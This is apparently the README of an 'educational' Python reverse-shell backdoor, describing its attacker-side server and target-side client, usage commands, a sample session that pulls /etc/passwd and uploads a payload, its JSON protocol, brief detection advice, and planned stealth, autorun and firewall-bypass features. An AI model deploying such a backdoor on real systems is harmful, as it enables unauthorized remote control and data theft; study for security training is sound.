# Reverse Shell Backdoor (Educational Project)

## ⚠️ DISCLAIMER
**This project is for educational and ethical hacking purposes only.**
Unauthorized access to systems without explicit permission is illegal and punishable under cybersecurity laws. Use this tool only in authorized testing environments, such as:
- Your own systems
- Lab environments designed for security testing
- Systems where you have explicit written permission to test

## Project Overview
This project demonstrates a reverse shell backdoor implementation using Python. It consists of two components:

1. **server.py** - Command & Control server (attacker's machine)
2. **client.py** - Reverse shell client (target machine)

## Features

### Core Functionality
- ✅ **Socket Programming**: TCP connection between client and server
- ✅ **JSON Data Exchange**: Structured command and response protocol
- ✅ **Command Execution**: Execute system commands remotely
- ✅ **File Transfer**: Upload and download files using Base64 encoding
- ✅ **Directory Navigation**: Change working directory on target system
- ✅ **Persistent Connection**: Auto-reconnect on connection loss
- ✅ **Cross-Platform**: Works on Windows, Linux, and macOS

### Commands Supported
| Command | Description | Example |
|---------|-------------|---------|
| `<command>` | Execute system command | `whoami`, `ls`, `dir` |
| `cd <path>` | Change directory | `cd /tmp`, `cd C:\Windows` |
| `download <remote> [local]` | Download file from target | `download /etc/passwd` |
| `upload <local> [remote]` | Upload file to target | `upload malware.exe C:\Temp\mal.exe` |
| `exit` | Close connection and exit | `exit` |
| `help` | Show help message | `help` |

## Installation

### Prerequisites
- Python 3.6 or higher
- Network connectivity between systems

### Setup
1. Clone or download the project files
2. No additional dependencies required (uses Python standard library only)

## Usage

### 1. Start the Server (Attacker's Machine)

```bash
python server.py -H 0.0.0.0 -p 4444
```

Options:
- `-H, --host`: Host IP to bind to (default: 0.0.0.0)
- `-p, --port`: Port to listen on (default: 4444)

### 2. Start the Client (Target Machine)

```bash
python client.py -H <server_ip> -p 4444
```

Options:
- `-H, --host`: Server IP address (required)
- `-p, --port`: Server port (default: 4444)

### 3. Interactive Shell Session

Once connected, the server provides an interactive shell:

```
shell@192.168.1.10> whoami
root

shell@192.168.1.10> cd /tmp

shell@192.168.1.10> download /etc/passwd
[+] Successfully uploaded file to passwd

shell@192.168.1.10> upload payload.exe /tmp/payload.exe
[+] File uploaded successfully

shell@192.168.1.10> exit
[*] Closing connection...
```

## Architecture

### Data Protocol
All communication uses JSON format:

```json
// Command from server
{
  "command": "exec|cd|download|upload|exit",
  "args": "command arguments",
  "data": "base64_encoded_file_data"
}

// Response from client
"command output or file data"
```

### File Transfer Process
1. **Download** (Client → Server):
   - Server requests file with `download` command
   - Client reads file and Base64 encodes it
   - Client sends encoded data to server
   - Server decodes and saves file

2. **Upload** (Server → Client):
   - Server reads local file and Base64 encodes it
   - Server sends `upload` command with encoded data
   - Client decodes and saves file

## Testing

Run the automated test suite:

```bash
python test_backdoor.py
```

Tests include:
- File transfer encoding/decoding
- Directory navigation
- JSON protocol validation
- Base64 encoding
- Command execution module

## Security Considerations

### Detection and Prevention
- **Network Monitoring**: Monitor for unusual outbound connections
- **Process Monitoring**: Watch for suspicious Python processes
- **File Integrity**: Monitor system files for unauthorized changes
- **Firewall Rules**: Restrict outbound connections from sensitive systems

### Defensive Measures
- Use intrusion detection systems (IDS)
- Implement network segmentation
- Apply principle of least privilege
- Regular security audits and penetration testing

## Project Structure
```
.
├── server.py          # Command & Control server
├── client.py          # Reverse shell client
├── test_backdoor.py   # Automated test suite
└── README.md          # Documentation
```

## Learning Outcomes
By completing this project, you will understand:
- Socket programming and network communication
- JSON data serialization
- Base64 encoding for data transfer
- Command execution and system interaction
- Reverse shell concepts and implementation
- Cybersecurity attack vectors and defense mechanisms

## Future Enhancements
- [ ] Add AES encryption for secure communication
- [ ] Implement multi-client handling
- [ ] Add stealth techniques (process hiding)
- [ ] Create GUI control panel
- [ ] Implement auto-run on startup
- [ ] Add HTTP tunneling for firewall bypass

## License
This project is for educational purposes only. The authors assume no liability for misuse of this software.

## Author
Educational Project for Cybersecurity Training

---

**Remember: With great power comes great responsibility. Use this knowledge ethically and legally.**
